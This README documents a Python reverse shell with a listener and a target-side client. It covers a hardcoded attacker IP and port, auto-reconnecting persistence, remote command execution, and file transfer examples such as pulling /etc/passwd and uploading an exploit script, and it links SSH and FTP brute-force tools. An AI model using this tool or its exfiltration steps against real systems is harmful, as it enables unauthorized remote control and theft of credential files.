# Reverse Shell Tool

A Python-based reverse shell implementation with file transfer capabilities. This tool consists of a server (listener) and client (target) that establish a persistent connection for remote command execution.

## Features

- **Remote Command Execution**: Execute commands on the target machine from the server
- **File Transfer**: Upload and download files between server and client
- **Directory Navigation**: Change directories on the target machine
- **Base64 Encoding**: Secure file transfer using base64 encoding
- **JSON Communication**: Structured data exchange between server and client
- **Connection Persistence**: Automatic reconnection attempts from client
- **Error Handling**: Comprehensive error handling for file operations

## Components

### Server (`server.py`)
- Listens for incoming connections from clients
- Provides an interactive shell interface
- Handles file uploads and downloads
- Manages command execution and result display

### Client (`client.py`)
- Connects to the server automatically
- Executes received commands on the target machine
- Handles file transfer operations
- Provides feedback for directory changes and file operations

## Requirements

- Python 3.x
- No external dependencies (uses only built-in libraries)

## Usage

### 1. Setup the Server (Attacker Machine)

```bash
cd "Reverse Shell"
python server.py
```

The server will start listening on `172.20.162.85:4444` by default.

### 2. Deploy the Client (Target Machine)

```bash
python client.py
```

The client will attempt to connect to the server and establish a reverse shell connection.

### 3. Interactive Commands

Once connected, you can use the following commands from the server:

#### Basic Commands
```bash
Shell#: whoami
Shell#: pwd
Shell#: ls
Shell#: dir  # Windows
```

#### Directory Navigation
```bash
Shell#: cd /path/to/directory
Shell#: cd C:\Windows  # Windows
```

#### File Operations
```bash
# Download file from target to server
Shell#: download /path/to/file.txt

# Upload file from server to target
Shell#: upload /path/to/local_file.txt
```

#### Exit
```bash
Shell#: exit
```

## Configuration

To change the IP address and port, modify both files:

**server.py:**
```python
server('YOUR_IP_HERE', YOUR_PORT_HERE)
```

**client.py:**
```python
server('YOUR_IP_HERE', YOUR_PORT_HERE)
```

## File Transfer Examples

### Downloading Files
```bash
# Download a text file
Shell#: download /etc/passwd

# Download a binary file
Shell#: download /usr/bin/ls

# Windows example
Shell#: download C:\Windows\System32\drivers\etc\hosts
```

### Uploading Files
```bash
# Upload a script
Shell#: upload exploit.py

# Upload a configuration file
Shell#: upload config.txt
```

## Error Handling

The tool includes comprehensive error handling for:
- **Connection Issues**: Client automatically retries connection every 5 seconds
- **File Not Found**: Graceful handling when files don't exist
- **Directory Errors**: Proper error messages for invalid directory changes
- **Permission Errors**: Handles cases where operations are not permitted

## Security Considerations

⚠️ **IMPORTANT SECURITY WARNING**

This tool is designed for:
- **Authorized penetration testing**
- **Educational purposes**
- **Security research**
- **System administration (with proper authorization)**

### Legal Disclaimer

**This tool should ONLY be used on systems you own or have explicit written permission to test. Unauthorized access to computer systems is illegal and may result in severe legal consequences including criminal charges.**

### Ethical Usage Guidelines

1. **Authorization**: Always obtain written permission before testing
2. **Scope**: Only use within the agreed testing scope
3. **Documentation**: Keep detailed logs of all activities
4. **Responsible Disclosure**: Report findings through proper channels
5. **Cleanup**: Remove all traces after authorized testing

## Technical Details

### Communication Protocol
- **Transport**: TCP sockets for reliable communication
- **Data Format**: JSON encoding for command/response structure
- **File Encoding**: Base64 encoding for binary file transfer
- **Buffering**: Dynamic buffer handling for large data transfers

### Connection Management
- **Server**: Single-threaded listener accepting one connection
- **Client**: Persistent connection with automatic retry mechanism
- **Timeout**: No explicit timeout (persistent connection)
- **Reconnection**: Client retries every 5 seconds on connection failure

### File Transfer Process
1. **Download**: Client reads file → base64 encode → JSON transfer → Server decode & save
2. **Upload**: Server reads file → base64 encode → JSON transfer → Client decode & save
3. **Error Handling**: Empty data signals file not found or permission errors

## Troubleshooting

### Common Issues

1. **Connection Refused**
   - Ensure server is running before starting client
   - Check firewall settings
   - Verify IP address and port configuration

2. **File Transfer Failures**
   - Check file permissions on both sides
   - Ensure sufficient disk space
   - Verify file paths are correct

3. **Command Execution Issues**
   - Some commands may require specific environments
   - Interactive commands (like editors) won't work properly
   - Long-running commands may cause timeouts

### Performance Tips

- Use absolute paths for file operations
- Keep file transfers under reasonable size limits
- Test network connectivity before deploying

## Related Projects

This reverse shell tool is part of a larger security testing toolkit that includes:
- [`SSHCracker-Advanced`](../SSHCracker-Advanced-/sshcracker.py) - SSH brute force tool
- [`FTPCracker-Advanced`](../FTPCracker-Advanced-/ftp_adv.py) - FTP brute force tool
- [`NetworkScanner`](../NetworkScanner/network_scanner.py) - Network discovery tool
- [`PortScanner`](../PortScanner/port_scanner.py) - Port scanning tool

## Contributing

Contributions are welcome for:
- Bug fixes
- Security improvements
- Feature enhancements
- Documentation updates

Please ensure all contributions maintain the educational and ethical focus of this project.

## License

This project is for educational and authorized security testing purposes only. Use responsibly and in compliance with all applicable laws and regulations.